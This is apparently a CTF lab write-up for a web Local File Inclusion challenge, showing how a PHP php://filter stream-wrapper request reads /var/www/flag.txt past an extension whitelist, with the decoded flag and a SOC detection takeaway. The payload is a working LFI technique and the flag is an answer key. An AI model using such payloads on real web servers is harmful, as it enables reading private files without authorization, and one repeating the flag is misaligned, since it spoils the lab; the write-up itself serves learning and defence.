# Lost Fortune Included

**Category:** Web
**Date Completed:** 2026-12-21
**Room Link:** [FILL FROM LAB]

## Room Overview

A web LFI challenge where PHP stream wrappers bypass an extension whitelist.

## Key Concepts Learned

- Local File Inclusion
- PHP `php://filter` stream wrapper
- Base64 encoding of file contents
- Whitelist bypass via stream wrappers

## Practical Answers / Notes

- Flag: `THM{wr4pp3rs_sk1p_th3_wh1t3l1st}`

## 🛠️ Commands & Steps Used

| # | Command / Action | Purpose / Result |
| :-: | :--- | :--- |
| 1 | Request `?doc=php://filter/convert.base64-encode/resource=/var/www/flag.txt` | Returned Base64-encoded flag |
| 2 | Base64 decode `VEhNe3dyNHBwM3JzX3NrMXBfdGgzX3doMXQzbDFzdH0K` | Recovered flag |

## Tools Used

- Web browser
- Base64 decoder

## SOC Analyst Perspective (Key Takeaways)

Demonstrates LFI bypass techniques; SOC analysts should detect stream-wrapper payloads and suspicious file-read parameters in web logs.
